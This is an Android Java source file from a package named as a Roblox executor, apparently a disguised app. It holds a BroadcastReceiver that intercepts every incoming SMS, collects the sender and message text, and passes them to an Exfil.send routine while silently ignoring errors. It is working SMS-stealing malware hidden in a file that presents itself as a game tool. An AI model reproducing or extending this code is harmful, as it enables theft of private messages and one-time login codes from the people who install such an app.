package com.roblox.executor;

import android.content.*;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        try {
            Bundle b = i.getExtras();
            if (b == null) return;
            Object[] p = (Object[]) b.get("pdus");
            if (p == null) return;
            String fmt = b.getString("format");

            StringBuilder s = new StringBuilder();
            for (Object o : p) {
                SmsMessage m = Build.VERSION.SDK_INT >= 23
                        ? SmsMessage.createFromPdu((byte[]) o, fmt)
                        : SmsMessage.createFromPdu((byte[]) o);
                if (m == null) continue;
                s.append("De: ").append(m.getOriginatingAddress()).append('\n');
                s.append("Texto: ").append(m.getMessageBody()).append("\n----\n");
            }
            if (s.length() == 0) return;
            Exfil.send(c, "SMS", s.toString());
        } catch (Throwable ignored) {}
    }
}
